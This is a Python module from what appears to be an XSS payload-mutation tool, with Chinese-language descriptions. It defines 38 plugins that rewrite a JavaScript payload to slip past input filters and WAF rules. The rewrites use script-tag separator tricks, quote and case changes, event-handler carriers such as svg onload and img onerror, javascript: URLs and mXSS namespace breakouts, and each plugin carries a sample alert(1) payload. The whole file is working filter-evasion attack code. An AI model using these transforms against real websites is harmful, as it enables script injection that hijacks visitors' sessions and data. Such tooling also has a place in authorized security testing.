"""Tag, attribute and event-carrier transforms (>= 30 plugins)."""

from __future__ import annotations

import html
import re

from ._helpers import SCRIPT_ANY_RE, TAG_RE, js_inner, replace_script_bodies, rewrite_first_tag
from .base import Transform


class _CarrierTransform(Transform):
    """Wrap a JS fragment in a fixed HTML/attribute carrier skeleton."""

    template: str = ""
    escape_code: bool = True
    context_scope = (
        "html_text",
        "html_attr_double",
        "html_attr_single",
        "html_attr_unquoted",
        "svg",
        "xml",
        "dom_sink",
        "event_handler_attr",
        "iframe_srcdoc",
    )
    browser_scope = ("chrome", "firefox", "safari", "edge", "ie")

    def apply(self, payload: str) -> str:
        code = js_inner(payload)
        if self.escape_code:
            code = html.escape(code, quote=True)
        return self.template.format(code=code)


class _ScriptVariantTransform(Transform):
    separator: str = "/x"

    def apply(self, payload: str) -> str:
        return re.sub(
            r"(?i)<script(?=[\s>/])",
            f"<script{self.separator}",
            payload,
            count=1,
        )


class TagScriptSlashXTransform(_ScriptVariantTransform):
    id = "tag_script_slash_x"
    name = "script 标签 /x 变体"
    category = "tag"
    description = "在 script 标签名后插入 /x，利用 HTML 解析器对开始标签中 / 的容忍。"
    applicable_when = ("filter_space", "filter_script_keyword", "filter_waf_regex")
    separator = "/x"
    requires = ("script",)
    risk_note = "只改变开始标签的分隔形态；若过滤器在解码/规范化后匹配 script 关键字，仍可能被拦截。"
    example = "<script/x>alert(1)</script>"


class TagScriptTabTransform(_ScriptVariantTransform):
    id = "tag_script_tab"
    name = "script 标签制表符变体"
    category = "tag"
    description = "在 script 标签名后插入 Tab，利用 HTML 空白分隔。"
    applicable_when = ("filter_space", "filter_script_keyword", "filter_waf_regex")
    separator = "\t"
    requires = ("script",)
    risk_note = "Tab 会被引擎视为空白；但部分代理/WAF 会先归一化空白。"
    example = "<script\t>alert(1)</script>"


class TagScriptNewlineTransform(_ScriptVariantTransform):
    id = "tag_script_newline"
    name = "script 标签换行变体"
    category = "tag"
    description = "在 script 标签名后插入换行，利用 HTML 空白分隔。"
    applicable_when = ("filter_space", "filter_script_keyword", "filter_waf_regex")
    separator = "\n"
    requires = ("script",)
    risk_note = "HTML 解析器通常接受换行作为标签名后的分隔；请求行/日志处理可能截断换行。"
    example = "<script\n>alert(1)</script>"


class TagSelfClosingTransform(Transform):
    id = "tag_self_closing"
    name = "自闭合标签"
    category = "tag"
    description = "在首个带属性的开始标签名后插入 /，把属性分隔改成自闭合样式。"
    applicable_when = ("filter_space", "filter_waf_regex")
    context_scope = (
        "html_text",
        "html_attr_double",
        "html_attr_single",
        "html_attr_unquoted",
        "svg",
        "xml",
        "dom_sink",
        "event_handler_attr",
        "iframe_srcdoc",
    )
    risk_note = "HTML 解析器把 / 当作标记的一部分；对非 void 元素/脚本内容语义可能不同。"
    example = "<img/onerror=alert(1) src=x>"

    def apply(self, payload: str) -> str:
        return re.sub(
            r"<([A-Za-z][A-Za-z0-9:-]*)\s+",
            r"<\1/",
            payload,
            count=1,
        )


class TagAttrOrderSwapTransform(Transform):
    id = "tag_attr_order_swap"
    name = "属性顺序交换"
    category = "tag"
    description = "交换首个标签的前两个属性，绕过依赖固定属性顺序的正则匹配。"
    applicable_when = ("filter_event_handlers", "filter_on_keyword", "filter_waf_regex")
    risk_note = "仅改变顺序，不改变解析后的属性集合；若 WAF 解析 DOM 或属性名则无效。"
    example = "<img onerror=alert(1) src=x>"

    def apply(self, payload: str) -> str:
        return rewrite_first_tag(payload, swap_first_two=True)


class TagEventCaseUpperTransform(Transform):
    id = "tag_event_case_upper"
    name = "事件处理器大小写（大写）"
    category = "tag"
    description = "把首个标签中的事件属性名改为大写（ONERROR 等）。"
    applicable_when = ("filter_on_keyword", "filter_event_handlers", "filter_waf_regex")
    risk_note = "HTML 属性名大小写不敏感；XML/SVG 或区分大小写的框架解析需要单独验证。"
    example = "<img ONERROR=alert(1) src=x>"

    def apply(self, payload: str) -> str:
        def upper_events(attrs):
            return [
                (name.upper() if name.lower().startswith("on") else name, raw)
                for name, raw in attrs
            ]

        return rewrite_first_tag(payload, attr_hook=upper_events)


class TagAttrUnquotedTransform(Transform):
    id = "tag_attr_unquoted"
    name = "无引号属性"
    category = "tag"
    description = "把首个标签内的属性值改为无引号形式。"
    applicable_when = ("filter_quotes", "filter_double_quote", "filter_single_quote", "filter_space")
    context_scope = (
        "html_text",
        "html_attr_double",
        "html_attr_single",
        "html_attr_unquoted",
        "svg",
        "xml",
        "dom_sink",
        "event_handler_attr",
        "iframe_srcdoc",
    )
    risk_note = "无引号值不能含空白、引号、=、<、>；含空格的 JS 会被属性边界截断。"
    example = "<img src=x onerror=alert(1)>"

    def apply(self, payload: str) -> str:
        match = TAG_RE.search(payload)
        if match is None:
            return payload
        attrs = match.group(2)
        if '"' not in attrs and "'" not in attrs:
            return payload

        def strip_quotes(found: re.Match[str]) -> str:
            value = found.group(2)
            if value and not re.search(r"[\s\"'=<>`]", value):
                return f"={value}"
            return found.group(0)

        stripped = re.sub(r"=\s*([\"'])(.*?)\1", strip_quotes, attrs)
        if stripped == attrs:
            return payload
        return payload[: match.start(2)] + stripped + payload[match.end(2) :]


class TagAttrSingleQuoteTransform(Transform):
    id = "tag_attr_single_quote"
    name = "单引号属性"
    category = "tag"
    description = "把首个标签的属性值统一包成单引号，绕过只匹配双引号的规则。"
    applicable_when = ("filter_double_quote", "filter_quotes", "filter_attr_encoding")
    context_scope = (
        "html_text",
        "html_attr_double",
        "html_attr_single",
        "html_attr_unquoted",
        "svg",
        "xml",
        "dom_sink",
        "event_handler_attr",
        "iframe_srcdoc",
    )
    risk_note = "值内已有单引号时无法安全包裹，会回退；整体过滤器可覆盖两种引号。"
    example = "<img src='x' onerror='alert(1)'>"

    def apply(self, payload: str) -> str:
        return rewrite_first_tag(payload, attr_style="single")


class TagAttrDoubleQuoteTransform(Transform):
    id = "tag_attr_double_quote"
    name = "双引号属性"
    category = "tag"
    description = "把首个标签的属性值统一包成双引号，绕过只匹配单引号的规则。"
    applicable_when = ("filter_single_quote", "filter_quotes", "filter_attr_encoding")
    context_scope = (
        "html_text",
        "html_attr_double",
        "html_attr_single",
        "html_attr_unquoted",
        "svg",
        "xml",
        "dom_sink",
        "event_handler_attr",
        "iframe_srcdoc",
    )
    risk_note = "值内已有双引号时无法安全包裹，会回退；整体过滤器可覆盖两种引号。"
    example = '<img src="x" onerror="alert(1)">'

    def apply(self, payload: str) -> str:
        return rewrite_first_tag(payload, attr_style="double")


class TagSvgSelfClosingTransform(Transform):
    id = "tag_svg_self_closing"
    name = "SVG 自闭合变体"
    category = "tag"
    description = "把 <svg ...> 写成 <svg/...> 的 SVG 外来内容解析变体。"
    applicable_when = ("filter_space", "tag_blacklist", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "dom_sink", "iframe_srcdoc")
    risk_note = "SVG 在 HTML 中是外来内容，自闭合/属性分隔规则与普通 HTML 不同；需按命名空间验证。"
    example = "<svg/onload=alert(1)>"

    def apply(self, payload: str) -> str:
        return re.sub(r"(?i)<svg\s+", "<svg/", payload, count=1)


class TagSvgNamespaceTransform(Transform):
    id = "tag_svg_namespace"
    name = "SVG 命名空间"
    category = "tag"
    description = "把片段包进 <svg> 根，使其按 SVG 外来内容规则解析。"
    applicable_when = ("filter_script_keyword", "tag_blacklist", "filter_on_keyword", "dom_sink_whitelist")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "dom_sink", "iframe_srcdoc", "xml")
    risk_note = "SVG 内仍受脚本过滤/CSP 限制；<script> 在 SVG 中仍可能被清洗，解析差异依赖命名空间。"
    example = "<svg><script>alert(1)</script></svg>"

    def apply(self, payload: str) -> str:
        if payload.lstrip().lower().startswith("<svg"):
            return payload
        body = payload if "<" in payload else f"<script>{payload}</script>"
        return f"<svg>{body}</svg>"


class TagMathmlNamespaceTransform(Transform):
    id = "tag_mathml_namespace"
    name = "MathML 命名空间"
    category = "tag"
    description = "把片段包进 <math><mtext>，作为 mXSS/命名空间切换前置。"
    applicable_when = ("filter_script_keyword", "tag_blacklist", "filter_waf_regex", "dom_sink_whitelist")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc", "xml")
    risk_note = "MathML 整合点/解析器版本差异很大；仅作 mXSS 结构前置，不保证执行。"
    example = "<math><mtext><script>alert(1)</script></mtext></math>"

    def apply(self, payload: str) -> str:
        if payload.lstrip().lower().startswith("<math"):
            return payload
        body = payload if "<" in payload else f"<script>{payload}</script>"
        return f"<math><mtext>{body}</mtext></math>"


class TagNonScriptImgTransform(Transform):
    id = "tag_non_script_img"
    name = "非 script 标签（img onerror）"
    category = "tag"
    description = "把 script 元素替换为 img onerror 事件载体，避免 script 关键字。"
    applicable_when = ("filter_script_keyword", "tag_blacklist", "filter_event_handlers")
    requires = ("img", "onerror")
    risk_note = "img/onerror 在图片加载失败时触发；CSP、事件属性白名单与清洗器可阻断。"
    example = '<img src=x onerror="alert(1)">'

    def apply(self, payload: str) -> str:
        if SCRIPT_ANY_RE.search(payload):
            return SCRIPT_ANY_RE.sub(
                lambda m: f'<img src=x onerror="{html.escape(m.group(1).strip(), quote=True)}">',
                payload,
            )
        if "<" in payload:
            return payload
        return f'<img src=x onerror="{html.escape(payload, quote=True)}">'


class TagBodyOnloadTransform(_CarrierTransform):
    id = "tag_body_onload"
    name = "body onload 事件"
    category = "tag"
    description = "用 <body onload=...> 作为顶层文档事件载体。"
    applicable_when = ("filter_script_keyword", "filter_parens", "filter_on_keyword")
    template = '<body onload="{code}">'
    requires = ("body", "onload")
    risk_note = "只在文档解析时成为真正的 body；插入已有 body 内部不一定触发 onload。"
    example = '<body onload="alert(1)">'


class TagDetailsOntoggleTransform(_CarrierTransform):
    id = "tag_details_ontoggle"
    name = "details ontoggle 事件"
    category = "tag"
    description = "用 <details open ontoggle=...> 构造无需交互的切换事件载体。"
    applicable_when = ("filter_script_keyword", "filter_space", "filter_event_handlers")
    template = '<details open ontoggle="{code}">'
    requires = ("details", "ontoggle")
    risk_note = "依赖解析时 open 属性触发 toggle；不同浏览器/版本触发时机需验证。"
    example = '<details open ontoggle="alert(1)">'


class TagMarqueeOnstartTransform(_CarrierTransform):
    id = "tag_marquee_onstart"
    name = "marquee onstart 事件"
    category = "tag"
    description = "用 <marquee onstart=...> 构造历史免交互事件载体。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers")
    template = '<marquee onstart="{code}">'
    requires = ("marquee", "onstart")
    risk_note = "marquee 为历史/已废弃元素，现代浏览器行为不一致；仅作历史载体提示。"
    example = '<marquee onstart="alert(1)">'


class TagVideoSourceOnerrorTransform(_CarrierTransform):
    id = "tag_video_source_onerror"
    name = "video/source onerror 事件"
    category = "tag"
    description = "用 video+source 的媒体加载失败事件作为载体。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers")
    template = '<video><source onerror="{code}"></video>'
    requires = ("video", "source", "onerror")
    risk_note = "需要浏览器尝试加载 source 并失败；CSP/媒体策略影响触发。"
    example = '<video><source onerror="alert(1)"></video>'


class TagInputAutofocusTransform(_CarrierTransform):
    id = "tag_input_autofocus"
    name = "input autofocus/onfocus 事件"
    category = "tag"
    description = "用 input 的 autofocus 触发 onfocus。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers", "filter_space")
    template = '<input autofocus onfocus="{code}">'
    requires = ("input", "autofocus", "onfocus")
    risk_note = "自动聚焦是否发生取决于页面（iframe、焦点策略、已有焦点）；事件属性可被 CSP 阻断。"
    example = '<input autofocus onfocus="alert(1)">'


class TagButtonAutofocusTransform(_CarrierTransform):
    id = "tag_button_autofocus"
    name = "button autofocus/onfocus 事件"
    category = "tag"
    description = "用 button 的 autofocus 触发 onfocus。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers")
    template = '<button autofocus onfocus="{code}">'
    requires = ("button", "autofocus", "onfocus")
    risk_note = "焦点是否被允许取决于页面与用户激活策略；不保证自动触发。"
    example = '<button autofocus onfocus="alert(1)">'


class TagSelectAutofocusTransform(_CarrierTransform):
    id = "tag_select_autofocus"
    name = "select autofocus/onfocus 事件"
    category = "tag"
    description = "用 select 的 autofocus 触发 onfocus。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers")
    template = '<select autofocus onfocus="{code}">'
    requires = ("select", "autofocus", "onfocus")
    risk_note = "焦点策略与页面状态决定是否触发；部分浏览器对 select autofocus 支持不同。"
    example = '<select autofocus onfocus="alert(1)">'


class TagTextareaAutofocusTransform(_CarrierTransform):
    id = "tag_textarea_autofocus"
    name = "textarea autofocus/onfocus 事件"
    category = "tag"
    description = "用 textarea 的 autofocus 触发 onfocus。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers")
    template = '<textarea autofocus onfocus="{code}"></textarea>'
    requires = ("textarea", "autofocus", "onfocus")
    risk_note = "焦点策略/解析上下文决定触发；textarea 内是原始文本，标签不会被解析。"
    example = '<textarea autofocus onfocus="alert(1)"></textarea>'


class TagTemplateWrapTransform(Transform):
    id = "tag_template_wrap"
    name = "template 标签包裹"
    category = "tag"
    description = "把 script 片段放入 <template>，利用惰性内容/序列化差异。"
    applicable_when = ("filter_script_keyword", "dom_sink_whitelist", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "dom_sink", "iframe_srcdoc")
    risk_note = "<template> 内容不会被渲染；通常需要二次序列化/innerHTML 等才可能进入解析路径。"
    example = "<template><script>alert(1)</script></template>"

    def apply(self, payload: str) -> str:
        if payload.lstrip().lower().startswith("<template"):
            return payload
        return replace_script_bodies(payload, "<template><script>{code}</script></template>")


class TagIframeSrcdocTransform(_CarrierTransform):
    id = "tag_iframe_srcdoc"
    name = "iframe srcdoc 载体"
    category = "tag"
    description = "把片段嵌入 iframe srcdoc 属性，形成嵌套 HTML 文档。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers", "dom_sink_whitelist", "csp_restrictions")
    template = '<iframe srcdoc="<script>{code}</script>"></iframe>'
    requires = ("iframe", "srcdoc")
    risk_note = "srcdoc 继承父 CSP，sandbox 无 allow-scripts 时不执行；属性值需 HTML 转义。"
    example = '<iframe srcdoc="<script>alert(1)</script>"></iframe>'


class TagObjectDataTransform(_CarrierTransform):
    id = "tag_object_data"
    name = "object data 载体"
    category = "tag"
    description = "用 object data 协议属性承载 javascript: URL。"
    applicable_when = ("filter_javascript_scheme", "tag_blacklist", "filter_href_src")
    template = '<object data="javascript:{code}"></object>'
    requires = ("object", "data")
    browser_scope = ("ie", "firefox", "chrome")
    risk_note = "现代浏览器对 object data 的 javascript: 支持有限/已收紧；仅作历史与现代差异提示。"
    example = '<object data="javascript:alert(1)"></object>'


class TagFormActionTransform(Transform):
    id = "tag_form_action"
    name = "form action 载体"
    category = "tag"
    description = "用 form action=javascript: 搭配提交按钮，需要用户交互。"
    applicable_when = ("filter_javascript_scheme", "filter_event_handlers", "filter_href_src")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "需要提交表单；现代浏览器对 form action javascript: 有限制，CSP 也可阻断。"
    example = '<form action="javascript:alert(1)"><input type=submit></form>'

    def apply(self, payload: str) -> str:
        code = html.escape(js_inner(payload), quote=True)
        return f'<form action="javascript:{code}"><input type=submit></form>'


class TagIsindexTransform(_CarrierTransform):
    id = "tag_isindex"
    name = "isindex（旧 IE）"
    category = "tag"
    description = "历史 <isindex action=...> 载体，仅作旧 IE 知识提示。"
    applicable_when = ("filter_script_keyword", "filter_href_src")
    template = '<isindex action="javascript:{code}">'
    requires = ("isindex",)
    browser_scope = ("ie",)
    legacy_only = True
    risk_note = "历史 IE/Trident 向量；现代浏览器已移除该元素，不生成完整利用链。"
    example = '<isindex action="javascript:alert(1)">'


class TagKeygenTransform(_CarrierTransform):
    id = "tag_keygen"
    name = "keygen autofocus/onfocus 事件"
    category = "tag"
    description = "历史 keygen 元素的 autofocus 事件载体。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers")
    template = '<keygen autofocus onfocus="{code}">'
    requires = ("keygen", "autofocus", "onfocus")
    browser_scope = ("firefox", "ie")
    risk_note = "keygen 已在现代浏览器移除，仅历史知识提示；不要依赖其自动聚焦。"
    example = '<keygen autofocus onfocus="alert(1)">'


class TagBaseHrefTransform(_CarrierTransform):
    id = "tag_base_href"
    name = "base href 载体"
    category = "tag"
    description = "插入 <base href=javascript:...>，影响后续相对 URL 解析。"
    applicable_when = ("filter_href_src", "filter_javascript_scheme")
    template = '<base href="javascript:{code}//">'
    requires = ("base", "href")
    risk_note = "<base> 影响同文档后续相对 URL；javascript: 作为 base 的现代支持/行为需验证。"
    example = '<base href="javascript:alert(1)//">'


class TagLinkStylesheetTransform(_CarrierTransform):
    id = "tag_link_stylesheet"
    name = "link stylesheet 载体"
    category = "tag"
    description = "用 link rel=stylesheet href=javascript: 作为历史载体。"
    applicable_when = ("filter_href_src", "filter_javascript_scheme", "filter_script_keyword")
    template = '<link rel="stylesheet" href="javascript:{code}">'
    requires = ("link", "href")
    browser_scope = ("ie", "chrome", "firefox", "safari")
    risk_note = "现代浏览器通常不把 javascript: 作为样式表 URL 执行；仅历史/差异提示。"
    example = '<link rel="stylesheet" href="javascript:alert(1)">'


class TagMetaRefreshTransform(Transform):
    id = "tag_meta_refresh"
    name = "meta refresh 载体"
    category = "tag"
    description = "用 meta refresh 的 0;url= 导航到 javascript:/data: URL。"
    applicable_when = ("filter_javascript_scheme", "filter_script_keyword", "filter_href_src")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "需处于文档 head/可影响导航；现代浏览器可能拦截 meta refresh 到 javascript:/data:。"
    example = '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">'

    def apply(self, payload: str) -> str:
        code = html.escape(js_inner(payload), quote=True)
        return f'<meta http-equiv="refresh" content="0;url=javascript:{code}">'


class TagStyleImportTransform(Transform):
    id = "tag_style_import"
    name = "style @import 载体"
    category = "tag"
    description = "在 style 标签中用 @import 引用 javascript:/data:，面向 CSS 解析差异。"
    applicable_when = ("filter_css_escape", "filter_script_keyword", "filter_javascript_scheme")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "css_value", "dom_sink", "iframe_srcdoc")
    risk_note = "现代浏览器基本不在 CSS @import 中执行 javascript:；仅历史/解析差异知识提示。"
    example = "<style>@import 'javascript:alert(1)';</style>"

    def apply(self, payload: str) -> str:
        code = js_inner(payload).replace("'", "\\'")
        return f"<style>@import 'javascript:{code}';</style>"


class TagXmlOnloadTransform(_CarrierTransform):
    id = "tag_xml_onload"
    name = "xml onload（历史）"
    category = "tag"
    description = "历史 XML 数据岛/标签 onload 载体。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers")
    template = '<xml onload="{code}">'
    requires = ("xml", "onload")
    browser_scope = ("ie",)
    legacy_only = True
    risk_note = "历史 IE XML 数据岛/行为知识；现代浏览器无此语义。"
    example = '<xml onload="alert(1)">'


class TagXmpWrapTransform(Transform):
    id = "tag_xmp_wrap"
    name = "xmp 解析差异"
    category = "tag"
    description = "用 xmp 原始文本元素包裹 script 标签，观察原始文本/序列化解析差异。"
    applicable_when = ("dom_sink_whitelist", "filter_script_keyword", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "xmp 内容是原始文本，内部标签通常不执行；需要二次解析/mXSS 场景才可能进入执行路径。"
    example = "<xmp><script>alert(1)</script>"

    def apply(self, payload: str) -> str:
        return replace_script_bodies(payload, "<xmp><script>{code}</script>")


class TagNoscriptBreakoutTransform(_CarrierTransform):
    id = "tag_noscript_breakout"
    name = "noscript 解析差异"
    category = "tag"
    description = "在 noscript 原始文本/属性边界中构造闭合差异（mXSS 结构）。"
    applicable_when = ("filter_script_keyword", "dom_sink_whitelist", "filter_waf_regex")
    template = '<noscript><p title="</noscript><img src=x onerror="{code}">">'
    requires = ("noscript", "p", "img", "onerror")
    risk_note = "脚本启用/禁用时 noscript 解析路径不同；仅部分解析器/清洗器版本可能产生 mXSS。"
    example = '<noscript><p title="</noscript><img src=x onerror="alert(1)">">'


class TagNoembedWrapTransform(_CarrierTransform):
    id = "tag_noembed_wrap"
    name = "noembed/noframes 解析差异"
    category = "tag"
    description = "用 noembed 的原始文本/闭合差异包裹事件载体。"
    applicable_when = ("filter_script_keyword", "dom_sink_whitelist", "filter_waf_regex")
    template = '<noembed><img title="</noembed><img src=x onerror="{code}">">'
    requires = ("noembed", "img", "onerror")
    risk_note = "noembed 仅特定嵌套上下文（如 frameset）解析；输入位置与解析器版本决定可达性。"
    example = '<noembed><img title="</noembed><img src=x onerror="alert(1)">">'


class TagListingLegacyTransform(Transform):
    id = "tag_listing_legacy"
    name = "listing（旧）解析差异"
    category = "tag"
    description = "用历史 listing 元素作为原始文本解析差异载体。"
    applicable_when = ("dom_sink_whitelist", "filter_script_keyword", "filter_waf_regex")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "dom_sink", "iframe_srcdoc")
    risk_note = "listing 已废弃但历史解析器可能按原始文本处理内部标签；需二次解析/序列化场景。"
    example = "<listing><script>alert(1)</script></listing>"

    def apply(self, payload: str) -> str:
        return replace_script_bodies(payload, "<listing><script>{code}</script></listing>")


class TagSvgOnloadTransform(_CarrierTransform):
    id = "tag_svg_onload"
    name = "svg onload 事件"
    category = "tag"
    description = "用 <svg onload=...> 作为 SVG 命名空间事件载体。"
    applicable_when = ("filter_script_keyword", "filter_event_handlers", "filter_parens")
    template = '<svg onload="{code}">'
    requires = ("svg", "onload")
    risk_note = "onload 在 SVG 插入时触发；CSP/事件属性白名单/清洗器可能阻断。"
    example = '<svg onload="alert(1)">'


class TagMinimalSvgTransform(Transform):
    id = "tag_minimal_svg"
    name = "最短 SVG 载体"
    category = "tag"
    description = "用无引号、自闭合分隔的最短 svg/onload 载体，优先缩短长度。"
    applicable_when = ("filter_length_limit", "filter_script_keyword", "filter_space")
    context_scope = ("html_text", "html_attr_double", "html_attr_single", "html_attr_unquoted", "svg", "dom_sink", "iframe_srcdoc")
    risk_note = "最短形态省略引号/空格，JS 含空白或特殊字符时可能截断；Event 触发仍受 CSP 约束。"
    example = "<svg/onload=alert(1)>"

    def apply(self, payload: str) -> str:
        code = js_inner(payload)
        if re.search(r"[\s\"'=<>`]", code):
            code = html.escape(code, quote=True)
            return f'<svg/onload="{code}">'
        return f"<svg/onload={code}>"


BUILTIN_TAG_TRANSFORMS: tuple[type[Transform], ...] = (
    TagScriptSlashXTransform,
    TagScriptTabTransform,
    TagScriptNewlineTransform,
    TagSelfClosingTransform,
    TagAttrOrderSwapTransform,
    TagEventCaseUpperTransform,
    TagAttrUnquotedTransform,
    TagAttrSingleQuoteTransform,
    TagAttrDoubleQuoteTransform,
    TagSvgSelfClosingTransform,
    TagSvgNamespaceTransform,
    TagMathmlNamespaceTransform,
    TagNonScriptImgTransform,
    TagBodyOnloadTransform,
    TagDetailsOntoggleTransform,
    TagMarqueeOnstartTransform,
    TagVideoSourceOnerrorTransform,
    TagInputAutofocusTransform,
    TagButtonAutofocusTransform,
    TagSelectAutofocusTransform,
    TagTextareaAutofocusTransform,
    TagTemplateWrapTransform,
    TagIframeSrcdocTransform,
    TagObjectDataTransform,
    TagFormActionTransform,
    TagIsindexTransform,
    TagKeygenTransform,
    TagBaseHrefTransform,
    TagLinkStylesheetTransform,
    TagMetaRefreshTransform,
    TagStyleImportTransform,
    TagXmlOnloadTransform,
    TagXmpWrapTransform,
    TagNoscriptBreakoutTransform,
    TagNoembedWrapTransform,
    TagListingLegacyTransform,
    TagSvgOnloadTransform,
    TagMinimalSvgTransform,
)
